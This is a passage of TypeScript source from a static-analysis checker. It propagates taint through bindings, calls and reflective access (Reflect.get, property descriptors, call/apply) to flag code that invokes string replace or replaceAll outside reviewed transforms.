): ReflectiveAcquisition | null {
  const getterOperations = (expression: ts.Expression): ReadonlySet<ReflectiveGetterKind> =>
    new Set(
      [...operationResolver.resolve(expression)].filter(
        (operation): operation is ReflectiveGetterKind =>
          operation === "object.descriptor" || operation === "reflect.descriptor" || operation === "reflect.get"
      )
    );
  const acquisition = (
    getterExpression: ts.Expression,
    keyExpression: ts.Expression | undefined
  ): ReflectiveAcquisition | null => {
    if (keyExpression === undefined) return null;
    const getters = getterOperations(getterExpression);
    return getters.size === 0 ? null : { getters, key: stringResolver.resolve(keyExpression) };
  };
  const arrayArgument = (expression: ts.Expression | undefined, index: number): ts.Expression | undefined => {
    if (expression === undefined) return undefined;
    const current = unwrapStaticExpression(expression);
    if (!ts.isArrayLiteralExpression(current)) return undefined;
    const element = current.elements[index];
    return element === undefined || ts.isOmittedExpression(element) || ts.isSpreadElement(element)
      ? undefined
      : element;
  };

  if (node.arguments.length >= 2) {
    const direct = acquisition(node.expression, node.arguments[1]);
    if (direct !== null) return direct;
  }

  const callee = unwrapStaticExpression(node.expression);
  if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
    const invocationNames = ts.isPropertyAccessExpression(callee)
      ? new Set([callee.name.text])
      : stringResolver.resolve(callee.argumentExpression).values;
    if (invocationNames.has("call")) {
      const called = acquisition(callee.expression, node.arguments[2]);
      if (called !== null) return called;
    }
    if (invocationNames.has("apply")) {
      const applied = acquisition(callee.expression, arrayArgument(node.arguments[1], 1));
      if (applied !== null) return applied;
    }
  }

  if (operationResolver.resolve(node.expression).has("reflect.apply")) {
    const getterExpression = node.arguments[0];
    const keyExpression = arrayArgument(node.arguments[2], 1);
    if (getterExpression !== undefined) return acquisition(getterExpression, keyExpression);
  }
  return null;
}

interface DynamicMethodTaintAnalysis {
  readonly expressionIsTainted: (expression: ts.Expression) => boolean;
}

const METHOD_VALUE_TAINT = 1;
const DESCRIPTOR_VALUE_TAINT = 2;

/**
 * Propagate unresolved computed/reflective method values by symbol, including
 * direct local argument-to-parameter flow and direct local function returns.
 */
function dynamicComputedMethodTaintAnalysis(
  sourceFile: ts.SourceFile,
  checker: ts.TypeChecker,
  methodResolver: ComputedMethodResolver,
  operationResolver: ReflectiveOperationResolver
): DynamicMethodTaintAnalysis {
  const valueEdges: Array<{ readonly expression: ts.Expression; readonly target: ts.Symbol }> = [];
  const returnEdges: Array<{ readonly expression: ts.Expression; readonly target: ts.Symbol }> = [];
  const propertyEdges: Array<{
    readonly expression: ts.Expression;
    readonly key: string;
    readonly owner: ts.Symbol;
  }> = [];
  const objectAliasEdges: Array<{ readonly source: ts.Symbol; readonly target: ts.Symbol }> = [];
  const propertyProjectionEdges: Array<{
    readonly key: string;
    readonly owner: ts.Expression;
    readonly target: ts.Symbol;
  }> = [];
  const callExpressions: ts.CallExpression[] = [];
  const localFunctions = new Map<ts.Symbol, Set<ts.FunctionLikeDeclaration>>();
  const functionSymbols = new Map<ts.FunctionLikeDeclaration, ts.Symbol>();

  const symbolOf = (identifier: ts.Identifier): ts.Symbol | null => {
    const parent = identifier.parent;
    if (ts.isShorthandPropertyAssignment(parent) && parent.name === identifier) {
      return checker.getShorthandAssignmentValueSymbol(parent) ?? checker.getSymbolAtLocation(identifier) ?? null;
    }
    return checker.getSymbolAtLocation(identifier) ?? null;
  };

  function exactStaticKey(name: ts.PropertyName): string | null {
    if (!ts.isComputedPropertyName(name)) return staticPropertyText(name);
    const resolution = methodResolver.resolve(name.expression);
    if (resolution.hasUnknown || resolution.values.size !== 1) return null;
    return [...resolution.values][0] ?? null;
  }

  function collectBindingProjectionEdges(pattern: ts.ObjectBindingPattern, owner: ts.Expression): void {
    for (const element of pattern.elements) {
      if (element.dotDotDotToken !== undefined || !ts.isIdentifier(element.name)) continue;
      const key = exactStaticKey(element.propertyName ?? element.name);
      const target = symbolOf(element.name);
      if (target === null) continue;
      if (key !== null) propertyProjectionEdges.push({ key, owner, target });
      if (element.initializer !== undefined) valueEdges.push({ expression: element.initializer, target });
    }
  }

  function collectArrayBindingProjectionEdges(pattern: ts.ArrayBindingPattern, owner: ts.Expression): void {
    for (const [index, element] of pattern.elements.entries()) {
      if (ts.isOmittedExpression(element)) continue;
      if (!ts.isIdentifier(element.name)) {
        collectAggregateBindingTargets(element.name, owner);
        continue;
      }
      const target = symbolOf(element.name);
      if (target === null) continue;
      if (element.dotDotDotToken === undefined) {
        propertyProjectionEdges.push({ key: String(index), owner, target });
      } else {
        // A rest binding may receive any tainted slot from this index onward.
        valueEdges.push({ expression: owner, target });
      }
      if (element.initializer !== undefined) valueEdges.push({ expression: element.initializer, target });
    }
  }

  function collectAggregateBindingTargets(pattern: ts.BindingName, owner: ts.Expression): void {
    if (ts.isIdentifier(pattern)) {
      const target = symbolOf(pattern);
      if (target !== null) valueEdges.push({ expression: owner, target });
      return;
    }
    for (const element of pattern.elements) {
      if (ts.isOmittedExpression(element)) continue;
      collectAggregateBindingTargets(element.name, owner);
      if (element.initializer !== undefined && ts.isIdentifier(element.name)) {
        const target = symbolOf(element.name);
        if (target !== null) valueEdges.push({ expression: element.initializer, target });
      }
    }
  }

  function collectAssignmentProjectionEdges(pattern: ts.ObjectLiteralExpression, owner: ts.Expression): void {
    for (const property of pattern.properties) {
      if (ts.isShorthandPropertyAssignment(property)) {
        const target = checker.getShorthandAssignmentValueSymbol(property) ?? symbolOf(property.name);
        if (target !== null) {
          propertyProjectionEdges.push({ key: property.name.text, owner, target });
          if (property.objectAssignmentInitializer !== undefined) {
            valueEdges.push({ expression: property.objectAssignmentInitializer, target });
          }
        }
        continue;
      }
      if (!ts.isPropertyAssignment(property)) continue;
      const targetExpression = flatAssignmentTarget(property.initializer);
      if (targetExpression === null) continue;
      const key = exactStaticKey(property.name);
      const target = symbolOf(targetExpression.target);
      if (target === null) continue;
      if (key !== null) propertyProjectionEdges.push({ key, owner, target });
      if (targetExpression.fallback !== undefined) {
        valueEdges.push({ expression: targetExpression.fallback, target });
      }
    }
  }

  function collectArrayAssignmentProjectionEdges(pattern: ts.ArrayLiteralExpression, owner: ts.Expression): void {
    for (const [index, element] of pattern.elements.entries()) {
      if (ts.isOmittedExpression(element)) continue;
      if (ts.isSpreadElement(element)) {
        const targetExpression = unwrapStaticExpression(element.expression);
        if (!ts.isIdentifier(targetExpression)) continue;
        const target = symbolOf(targetExpression);
        if (target !== null) valueEdges.push({ expression: owner, target });
        continue;
      }
      const targetExpression = flatAssignmentTarget(element);
      if (targetExpression === null) {
        collectAggregateAssignmentTargets(element, owner);
        continue;
      }
      const target = symbolOf(targetExpression.target);
      if (target === null) continue;
      propertyProjectionEdges.push({ key: String(index), owner, target });
      if (targetExpression.fallback !== undefined) {
        valueEdges.push({ expression: targetExpression.fallback, target });
      }
    }
  }

  function collectAggregateAssignmentTargets(expression: ts.Expression, owner: ts.Expression): void {
    const current = unwrapStaticExpression(expression);
    if (ts.isIdentifier(current)) {
      const target = symbolOf(current);
      if (target !== null) valueEdges.push({ expression: owner, target });
      return;
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
      collectAggregateAssignmentTargets(current.left, owner);
      return;
    }
    if (ts.isArrayLiteralExpression(current)) {
      for (const element of current.elements) {
        if (ts.isOmittedExpression(element)) continue;
        collectAggregateAssignmentTargets(ts.isSpreadElement(element) ? element.expression : element, owner);
      }
      return;
    }
    if (ts.isObjectLiteralExpression(current)) {
      for (const property of current.properties) {
        if (ts.isShorthandPropertyAssignment(property)) {
          collectAggregateAssignmentTargets(property.name, owner);
        } else if (ts.isPropertyAssignment(property)) {
          collectAggregateAssignmentTargets(property.initializer, owner);
        } else if (ts.isSpreadAssignment(property)) {
          collectAggregateAssignmentTargets(property.expression, owner);
        }
      }
    }
  }

  function registerFunction(symbol: ts.Symbol | null, declaration: ts.FunctionLikeDeclaration): void {
    if (symbol === null) return;
    const declarations = localFunctions.get(symbol) ?? new Set<ts.FunctionLikeDeclaration>();
    declarations.add(declaration);
    localFunctions.set(symbol, declarations);
    functionSymbols.set(declaration, symbol);
  }
  function collectFunctions(node: ts.Node): void {
    if (ts.isFunctionDeclaration(node) && node.name !== undefined) {
      registerFunction(symbolOf(node.name), node);
    } else if (ts.isVariableDeclaration(node) && ts.isIdentifier(node.name) && node.initializer !== undefined) {
      const initializer = unwrapStaticExpression(node.initializer);
      if (ts.isArrowFunction(initializer) || ts.isFunctionExpression(initializer)) {
        registerFunction(symbolOf(node.name), initializer);
      }
    }
    ts.forEachChild(node, collectFunctions);
  }
  collectFunctions(sourceFile);

  function collectReturns(declaration: ts.FunctionLikeDeclaration, symbol: ts.Symbol): void {
    if (ts.isArrowFunction(declaration) && !ts.isBlock(declaration.body)) {
      returnEdges.push({ expression: declaration.body, target: symbol });
      return;
    }
    const body = declaration.body;
    if (body === undefined) return;
    function visitReturn(node: ts.Node): void {
      if (node !== body && ts.isFunctionLike(node)) return;
      if (ts.isReturnStatement(node) && node.expression !== undefined) {
        returnEdges.push({ expression: node.expression, target: symbol });
      }
      ts.forEachChild(node, visitReturn);
    }
    visitReturn(body);
  }
  for (const [declaration, symbol] of functionSymbols) collectReturns(declaration, symbol);

  function collectObjectLiteralEdges(owner: ts.Symbol, object: ts.ObjectLiteralExpression): void {
    for (const property of object.properties) {
      if (ts.isPropertyAssignment(property)) {
        const key = exactStaticKey(property.name);
        if (key !== null) propertyEdges.push({ expression: property.initializer, key, owner });
      } else if (ts.isShorthandPropertyAssignment(property)) {
        propertyEdges.push({ expression: property.name, key: property.name.text, owner });
      }
    }
  }

  /** Bind statically indexed array slots to the same property-taint lattice as object carriers. */
  function collectArrayLiteralEdges(owner: ts.Symbol, array: ts.ArrayLiteralExpression): void {
    for (const [index, element] of array.elements.entries()) {
      if (ts.isOmittedExpression(element) || ts.isSpreadElement(element)) continue;
      propertyEdges.push({ expression: element, key: String(index), owner });
    }
  }

  function collectLiteralCarrierEdges(owner: ts.Symbol, expression: ts.Expression): void {
    const current = unwrapStaticExpression(expression);
    if (ts.isObjectLiteralExpression(current)) collectObjectLiteralEdges(owner, current);
    if (ts.isArrayLiteralExpression(current)) collectArrayLiteralEdges(owner, current);
  }

  function collectObjectAliasEdges(source: ts.Symbol, target: ts.Symbol): void {
    objectAliasEdges.push({ source, target }, { source: target, target: source });
  }

  function collectEdges(node: ts.Node): void {
    if (ts.isVariableDeclaration(node) && ts.isIdentifier(node.name) && node.initializer !== undefined) {
      const target = symbolOf(node.name);
      if (target !== null) {
        valueEdges.push({ expression: node.initializer, target });
        const initializer = unwrapStaticExpression(node.initializer);
        collectLiteralCarrierEdges(target, initializer);
        if (ts.isIdentifier(initializer)) {
          const source = symbolOf(initializer);
          if (source !== null) collectObjectAliasEdges(source, target);
        }
      }
    } else if (
      ts.isVariableDeclaration(node) &&
      ts.isObjectBindingPattern(node.name) &&
      node.initializer !== undefined
    ) {
      collectBindingProjectionEdges(node.name, node.initializer);
    } else if (
      ts.isVariableDeclaration(node) &&
      ts.isArrayBindingPattern(node.name) &&
      node.initializer !== undefined
    ) {
      collectArrayBindingProjectionEdges(node.name, node.initializer);
    }
    if (ts.isBinaryExpression(node) && isAliasAssignmentToken(node.operatorToken.kind)) {
      const left = unwrapStaticExpression(node.left);
      if (ts.isIdentifier(left)) {
        const target = symbolOf(left);
        if (target !== null) {
          valueEdges.push({ expression: node.right, target });
          const right = unwrapStaticExpression(node.right);
          collectLiteralCarrierEdges(target, right);
          if (ts.isIdentifier(right)) {
            const source = symbolOf(right);
            if (source !== null) collectObjectAliasEdges(source, target);
          }
        }
      } else if (node.operatorToken.kind === ts.SyntaxKind.EqualsToken && ts.isObjectLiteralExpression(left)) {
        collectAssignmentProjectionEdges(left, node.right);
      } else if (node.operatorToken.kind === ts.SyntaxKind.EqualsToken && ts.isArrayLiteralExpression(left)) {
        collectArrayAssignmentProjectionEdges(left, node.right);
      } else if (ts.isPropertyAccessExpression(left) || ts.isElementAccessExpression(left)) {
        const ownerExpression = unwrapStaticExpression(left.expression);
        const keyResolution = ts.isPropertyAccessExpression(left)
          ? { hasUnknown: false, values: new Set([left.name.text]) }
          : methodResolver.resolve(left.argumentExpression);
        const key =
          !keyResolution.hasUnknown && keyResolution.values.size === 1 ? ([...keyResolution.values][0] ?? null) : null;
        if (ts.isIdentifier(ownerExpression) && key !== null) {
          const owner = symbolOf(ownerExpression);
          if (owner !== null) propertyEdges.push({ expression: node.right, key, owner });
        }
      }
    }
    if (ts.isForOfStatement(node)) {
      const owner = node.expression;
      const initializer = node.initializer;
      if (ts.isVariableDeclarationList(initializer)) {
        for (const declaration of initializer.declarations) {
          if (ts.isIdentifier(declaration.name)) {
            const target = symbolOf(declaration.name);
            if (target !== null) valueEdges.push({ expression: owner, target });
          } else if (ts.isArrayBindingPattern(declaration.name)) {
            collectArrayBindingProjectionEdges(declaration.name, owner);
          } else {
            collectAggregateBindingTargets(declaration.name, owner);
          }
        }
      } else {
        const targetExpression = unwrapStaticExpression(initializer);
        if (ts.isIdentifier(targetExpression)) {
          const target = symbolOf(targetExpression);
          if (target !== null) valueEdges.push({ expression: owner, target });
        } else {
          collectAggregateAssignmentTargets(initializer, owner);
        }
      }
    }
    if (ts.isCallExpression(node)) {
      callExpressions.push(node);
    }
    ts.forEachChild(node, collectEdges);
  }
  collectEdges(sourceFile);

  // Close direct local function identity over exact-symbol aliases before
  // deriving argument-to-parameter edges at any call site.
  for (let pass = 0; pass <= valueEdges.length; pass++) {
    let changed = false;
    for (const edge of valueEdges) {
      const source = unwrapStaticExpression(edge.expression);
      if (!ts.isIdentifier(source)) continue;
      const sourceSymbol = symbolOf(source);
      const sourceDeclarations = sourceSymbol === null ? undefined : localFunctions.get(sourceSymbol);
      if (sourceDeclarations === undefined) continue;
      const targetDeclarations = localFunctions.get(edge.target) ?? new Set<ts.FunctionLikeDeclaration>();
      const before = targetDeclarations.size;
      for (const declaration of sourceDeclarations) targetDeclarations.add(declaration);
      if (targetDeclarations.size !== before) {
        localFunctions.set(edge.target, targetDeclarations);
        changed = true;
      }
    }
    if (!changed) break;
  }
  const collectParameterFlow = (parameter: ts.ParameterDeclaration, argument: ts.Expression): void => {
    if (ts.isIdentifier(parameter.name)) {
      const target = symbolOf(parameter.name);
      if (target !== null) valueEdges.push({ expression: argument, target });
    } else if (ts.isObjectBindingPattern(parameter.name)) {
      collectBindingProjectionEdges(parameter.name, argument);
    } else if (ts.isArrayBindingPattern(parameter.name)) {
      collectArrayBindingProjectionEdges(parameter.name, argument);
    }
  };
  for (const call of callExpressions) {
    const callee = unwrapStaticExpression(call.expression);
    if (ts.isIdentifier(callee)) {
      const calleeSymbol = symbolOf(callee);
      const declarations = calleeSymbol === null ? undefined : localFunctions.get(calleeSymbol);
      if (declarations !== undefined) {
        for (const declaration of declarations) {
          for (const [index, parameter] of declaration.parameters.entries()) {
            const argumentsForParameter =
              parameter.dotDotDotToken === undefined
                ? call.arguments.slice(index, index + 1)
                : call.arguments.slice(index);
            for (const argument of argumentsForParameter) collectParameterFlow(parameter, argument);
          }
        }
      }
    }
    if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
      const methods = ts.isPropertyAccessExpression(callee)
        ? new Set([callee.name.text])
        : methodResolver.resolve(callee.argumentExpression).values;
      const elementCallbackIndex = methods.has("reduce") || methods.has("reduceRight") ? 1 : 0;
      const isElementCallback = [
        "every",
        "filter",
        "find",
        "findIndex",
        "findLast",
        "findLastIndex",
        "flatMap",
        "forEach",
        "map",
        "reduce",
        "reduceRight",
        "some"
      ].some((method) => methods.has(method));
      const callbackExpression = call.arguments[0];
      if (!isElementCallback || callbackExpression === undefined) continue;
      const callback = unwrapStaticExpression(callbackExpression);
      let declarations: ReadonlySet<ts.FunctionLikeDeclaration> | undefined;
      if (ts.isArrowFunction(callback) || ts.isFunctionExpression(callback)) {
        declarations = new Set([callback]);
      } else if (ts.isIdentifier(callback)) {
        const callbackSymbol = symbolOf(callback);
        declarations = callbackSymbol === null ? undefined : localFunctions.get(callbackSymbol);
      }
      if (declarations === undefined) continue;
      for (const declaration of declarations) {
        const parameter = declaration.parameters[elementCallbackIndex];
        if (parameter !== undefined) collectParameterFlow(parameter, callee.expression);
      }
    }
  }

  const taintedValues = new Map<ts.Symbol, number>();
  const taintedReturns = new Map<ts.Symbol, number>();
  const taintedProperties = new Map<ts.Symbol, Map<string, number>>();

  function mergeTaint(map: Map<ts.Symbol, number>, symbol: ts.Symbol, taint: number): boolean {
    const before = map.get(symbol) ?? 0;
    const after = before | taint;
    if (after === before) return false;
    map.set(symbol, after);
    return true;
  }

  function propertyTaint(owner: ts.Symbol, key: string): number {
    return taintedProperties.get(owner)?.get(key) ?? 0;
  }

  function mergePropertyTaint(owner: ts.Symbol, key: string, taint: number): boolean {
    const properties = taintedProperties.get(owner) ?? new Map<string, number>();
    const before = properties.get(key) ?? 0;
    const after = before | taint;
    if (after === before) return false;
    properties.set(key, after);
    taintedProperties.set(owner, properties);
    return true;
  }

  /**
   * Rest bindings are array carriers whose complete local argument/destructure
   * ingress is represented by value edges above. Selecting one of their values
   * therefore propagates existing aggregate taint instead of manufacturing a
   * possible String.replace/replaceAll method solely from the computed index.
   */
  function isTrackedRestArrayCarrier(
    expression: ts.Expression,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): boolean {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return (
        isTrackedRestArrayCarrier(current.whenTrue, resolving) &&
        isTrackedRestArrayCarrier(current.whenFalse, resolving)
      );
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result !== undefined && isTrackedRestArrayCarrier(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return isTrackedRestArrayCarrier(current.right, resolving);
    }
    if (!ts.isIdentifier(current)) return false;
    const symbol = symbolOf(current);
    if (symbol === null || resolving.has(symbol)) return false;
    const nextResolving = new Set([...resolving, symbol]);
    return (symbol.declarations ?? []).some((declaration) => {
      if (ts.isParameter(declaration) && ts.isIdentifier(declaration.name)) {
        return declaration.dotDotDotToken !== undefined;
      }
      if (ts.isBindingElement(declaration) && declaration.dotDotDotToken !== undefined) return true;
      return (
        ts.isVariableDeclaration(declaration) &&
        ts.isIdentifier(declaration.name) &&
        declaration.initializer !== undefined &&
        isTrackedRestArrayCarrier(declaration.initializer, nextResolving)
      );
    });
  }

  const expressionTaint = (expression: ts.Expression): number => {
    const current = unwrapStaticExpression(expression);
    if (ts.isAwaitExpression(current)) return expressionTaint(current.expression);
    if (ts.isIdentifier(current)) {
      const symbol = symbolOf(current);
      return symbol === null ? 0 : (taintedValues.get(symbol) ?? 0);
    }
    if (ts.isConditionalExpression(current)) {
      return expressionTaint(current.whenTrue) | expressionTaint(current.whenFalse);
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result === undefined ? 0 : expressionTaint(result);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return expressionTaint(current.right);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return expressionTaint(current.left) | expressionTaint(current.right);
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      const leftTaint = current.operatorToken.kind === ts.SyntaxKind.EqualsToken ? 0 : expressionTaint(current.left);
      return leftTaint | expressionTaint(current.right);
    }
    if (ts.isCallExpression(current)) {
      const acquisition = reflectiveAcquisition(current, operationResolver, methodResolver);
      if (
        acquisition?.key.hasUnknown &&
        !acquisition.key.values.has("replace") &&
        !acquisition.key.values.has("replaceAll")
      ) {
        let taint = 0;
        if (acquisition.getters.has("reflect.get")) taint |= METHOD_VALUE_TAINT;
        if (acquisition.getters.has("object.descriptor") || acquisition.getters.has("reflect.descriptor")) {
          taint |= DESCRIPTOR_VALUE_TAINT;
        }
        return taint;
      }
      const callee = unwrapStaticExpression(current.expression);
      if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
        const methodNames = ts.isPropertyAccessExpression(callee)
          ? new Set([callee.name.text])
          : methodResolver.resolve(callee.argumentExpression).values;
        if (methodNames.has("bind") && (expressionTaint(callee.expression) & METHOD_VALUE_TAINT) !== 0) {
          return METHOD_VALUE_TAINT;
        }
        // Array projection APIs return a value selected from their carrier.
        // Conservatively propagate aggregate carrier taint through every such
        // call result; no diagnostic is emitted unless that result is invoked.
        const ownerTaint = expressionTaint(callee.expression) & METHOD_VALUE_TAINT;
        if (ownerTaint !== 0) {
          if (methodNames.has("at")) {
            const key = computedMethodText(current.arguments[0], methodResolver);
            return key === null ? ownerTaint : projectedPropertyTaint(callee.expression, key) | ownerTaint;
          }
          return ownerTaint;
        }
      }
      if (!ts.isIdentifier(callee)) return 0;
      const symbol = symbolOf(callee);
      return symbol === null ? 0 : (taintedReturns.get(symbol) ?? 0);
    }
    if (ts.isPropertyAccessExpression(current) || ts.isElementAccessExpression(current)) {
      const owner = unwrapStaticExpression(current.expression);
      const propertyResolution = ts.isPropertyAccessExpression(current)
        ? { hasUnknown: false, values: new Set([current.name.text]) }
        : methodResolver.resolve(current.argumentExpression);
      let taint = 0;
      for (const propertyName of propertyResolution.values) {
        taint |= projectedPropertyTaint(owner, propertyName);
      }
      if (ts.isElementAccessExpression(current)) {
        if (propertyResolution.values.has("replace") || propertyResolution.values.has("replaceAll")) {
          taint |= METHOD_VALUE_TAINT;
        }
        if (propertyResolution.hasUnknown) {
          taint |= isTrackedRestArrayCarrier(owner) ? expressionTaint(owner) : METHOD_VALUE_TAINT;
        }
      }
      return taint;
    }
    if (ts.isArrayLiteralExpression(current)) {
      let taint = 0;
      for (const element of current.elements) {
        if (ts.isOmittedExpression(element)) continue;
        taint |= expressionTaint(ts.isSpreadElement(element) ? element.expression : element);
      }
      return taint;
    }
    return 0;
  };

  function projectedPropertyTaint(ownerExpression: ts.Expression, key: string): number {
    const owner = unwrapStaticExpression(ownerExpression);
    if (ts.isConditionalExpression(owner)) {
      return projectedPropertyTaint(owner.whenTrue, key) | projectedPropertyTaint(owner.whenFalse, key);
    }
    if (ts.isCommaListExpression(owner)) {
      const result = owner.elements[owner.elements.length - 1];
      return result === undefined ? 0 : projectedPropertyTaint(result, key);
    }
    if (ts.isBinaryExpression(owner) && owner.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return projectedPropertyTaint(owner.right, key);
    }
    if (ts.isBinaryExpression(owner) && isLogicalValueToken(owner.operatorToken.kind)) {
      return projectedPropertyTaint(owner.left, key) | projectedPropertyTaint(owner.right, key);
    }
    if (ts.isBinaryExpression(owner) && isAliasAssignmentToken(owner.operatorToken.kind)) {
      const leftTaint =
        owner.operatorToken.kind === ts.SyntaxKind.EqualsToken ? 0 : projectedPropertyTaint(owner.left, key);
      return leftTaint | projectedPropertyTaint(owner.right, key);
    }
    let taint = key === "value" && (expressionTaint(owner) & DESCRIPTOR_VALUE_TAINT) !== 0 ? METHOD_VALUE_TAINT : 0;
    if (ts.isObjectLiteralExpression(owner)) {
      for (const property of owner.properties) {
        if (
          (ts.isPropertyAssignment(property) || ts.isShorthandPropertyAssignment(property)) &&
          exactStaticKey(property.name) === key
        ) {
          taint |= expressionTaint(ts.isPropertyAssignment(property) ? property.initializer : property.name);
        }
      }
    }
    if (ts.isArrayLiteralExpression(owner) && /^(?:0|[1-9]\d*)$/u.test(key)) {
      const element = owner.elements[Number(key)];
      if (element !== undefined && !ts.isOmittedExpression(element) && !ts.isSpreadElement(element)) {
        taint |= expressionTaint(element);
      }
    }
    if (/^(?:0|[1-9]\d*)$/u.test(key)) taint |= expressionTaint(owner);
    if (ts.isIdentifier(owner)) {
      const ownerSymbol = symbolOf(owner);
      if (ownerSymbol !== null) taint |= propertyTaint(ownerSymbol, key);
    }
    return taint;
  }

  const edgeCount =
    valueEdges.length +
    returnEdges.length +
    propertyEdges.length +
    objectAliasEdges.length +
    propertyProjectionEdges.length;
  for (let pass = 0; pass <= edgeCount; pass++) {
    let changed = false;
    for (const edge of valueEdges) {
      if (mergeTaint(taintedValues, edge.target, expressionTaint(edge.expression))) changed = true;
      const source = unwrapStaticExpression(edge.expression);
      if (ts.isIdentifier(source)) {
        const sourceSymbol = symbolOf(source);
        if (sourceSymbol !== null && mergeTaint(taintedReturns, edge.target, taintedReturns.get(sourceSymbol) ?? 0)) {
          changed = true;
        }
      }
    }
    for (const edge of returnEdges) {
      if (mergeTaint(taintedReturns, edge.target, expressionTaint(edge.expression))) changed = true;
    }
    for (const edge of propertyEdges) {
      if (mergePropertyTaint(edge.owner, edge.key, expressionTaint(edge.expression))) changed = true;
    }
    for (const edge of objectAliasEdges) {
      const sourceProperties = taintedProperties.get(edge.source);
      if (sourceProperties === undefined) continue;
      for (const [key, taint] of sourceProperties) {
        if (mergePropertyTaint(edge.target, key, taint)) changed = true;
      }
    }
    for (const edge of propertyProjectionEdges) {
      if (mergeTaint(taintedValues, edge.target, projectedPropertyTaint(edge.owner, edge.key))) changed = true;
    }
    if (!changed) break;
  }
  return { expressionIsTainted: (expression) => (expressionTaint(expression) & METHOD_VALUE_TAINT) !== 0 };
}

/** True when an extracted unresolved computed value reaches an invocation sink. */
function isTaintedDynamicMethodInvocation(
  node: ts.CallExpression,
  analysis: DynamicMethodTaintAnalysis,
  methodResolver: ComputedMethodResolver,
  operationResolver: ReflectiveOperationResolver
): boolean {
  const firstArgument = node.arguments[0];
  if (
    operationResolver.resolve(node.expression).has("reflect.apply") &&
    firstArgument !== undefined &&
    analysis.expressionIsTainted(firstArgument)
  ) {
    return true;
  }
  const callee = unwrapStaticExpression(node.expression);
  if (ts.isElementAccessExpression(callee)) {
    const directMethod = computedMethodText(callee.argumentExpression, methodResolver);
    if (
      directMethod === "replace" ||
      directMethod === "replaceAll" ||
      isUnresolvedComputedMethod(callee.argumentExpression, methodResolver)
    ) {
      return false;
    }
  }
  if (
    (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) &&
    ts.isElementAccessExpression(unwrapStaticExpression(callee.expression)) &&
    isUnresolvedComputedMethod(
      (unwrapStaticExpression(callee.expression) as ts.ElementAccessExpression).argumentExpression,
      methodResolver
    )
  ) {
    return false;
  }
  if (analysis.expressionIsTainted(callee)) return true;
  if (
    (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) &&
    analysis.expressionIsTainted(callee.expression)
  ) {
    const methods = ts.isPropertyAccessExpression(callee)
      ? new Set([callee.name.text])
      : methodResolver.resolve(callee.argumentExpression).values;
    return methods.has("call") || methods.has("apply");
  }
  return false;
}

/** True when an extracted unresolved computed value reaches a tagged-template sink. */
function isTaintedDynamicMethodTagInvocation(
  node: ts.TaggedTemplateExpression,
  analysis: DynamicMethodTaintAnalysis,
  methodResolver: ComputedMethodResolver
): boolean {
  const tag = unwrapStaticExpression(node.tag);
  if (ts.isElementAccessExpression(tag) && isUnresolvedComputedMethod(tag.argumentExpression, methodResolver)) {
    return false;
  }
  return analysis.expressionIsTainted(tag);
}

/**
 * Resolve a statically replace-spelled reflective acquisition through exact
 * unshadowed built-ins or the explicitly reviewed lexical alias forms. Unknown
 * keys are handled separately by the invocation-taint analysis, so passive Proxy forwarding is
 * not mislabeled as an executed mutation.
 */
function reflectiveReplaceMethod(
  node: ts.CallExpression,
  operationResolver: ReflectiveOperationResolver,
  methodResolver: ComputedMethodResolver
): ForbiddenReplaceMethod | null {
  const acquisition = reflectiveAcquisition(node, operationResolver, methodResolver);
  if (acquisition === null) return null;
  if (acquisition.key.values.has("replace")) return "replace";
  return acquisition.key.values.has("replaceAll") ? "replaceAll" : null;
}

/** Reject raw replace-spelled method access except exact, live reviewed transforms. */
function repositoryMutationOracleProblems(filename: string, source: string): string[] {
  const { checker, sourceFile } = bindOracleSource(filename, source);
  const problems: string[] = [];
  const reviewedTransformCounts = new Map<ReviewedOrdinaryTransformId, number>();
  const methodResolver = computedMethodResolver(checker);
  const operationResolver = reflectiveOperationResolver(sourceFile, checker, methodResolver);
  const dynamicMethodTaint = dynamicComputedMethodTaintAnalysis(sourceFile, checker, methodResolver, operationResolver);

  function location(node: ts.Node): string {
    const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
    return `${position.line + 1}:${position.character + 1}`;
  }

  function visit(node: ts.Node): void {
    if (ts.isCallExpression(node)) {
      const reflectiveMethod = reflectiveReplaceMethod(node, operationResolver, methodResolver);
      if (reflectiveMethod !== null) {
        problems.push(`${filename}:${location(node)} reflectively acquires raw .${reflectiveMethod}`);
      }
    }
    if (
      ts.isCallExpression(node) &&
      isTaintedDynamicMethodInvocation(node, dynamicMethodTaint, methodResolver, operationResolver)
    ) {
      problems.push(
        `${filename}:${location(node)} invokes a value extracted from an unresolved dynamic computed method; ` +
          "replace/replaceAll cannot be excluded"
      );
    }
    if (
      ts.isTaggedTemplateExpression(node) &&
      isTaintedDynamicMethodTagInvocation(node, dynamicMethodTaint, methodResolver)
    ) {
      problems.push(
        `${filename}:${location(node)} invokes a value extracted from an unresolved dynamic computed method; ` +
          "replace/replaceAll cannot be excluded"
      );
    }
    if (ts.isPropertyAccessExpression(node) || ts.isElementAccessExpression(node)) {
      const method = ts.isPropertyAccessExpression(node)
        ? staticPropertyText(node.name)
        : computedMethodText(node.argumentExpression, methodResolver);
      if ((method === "replace" || method === "replaceAll") && !isTypeOnlyAccess(node)) {
        const reviewedId = ts.isPropertyAccessExpression(node)
          ? reviewedOrdinaryTransformId(filename, node, sourceFile)
          : null;
        if (reviewedId !== null) {
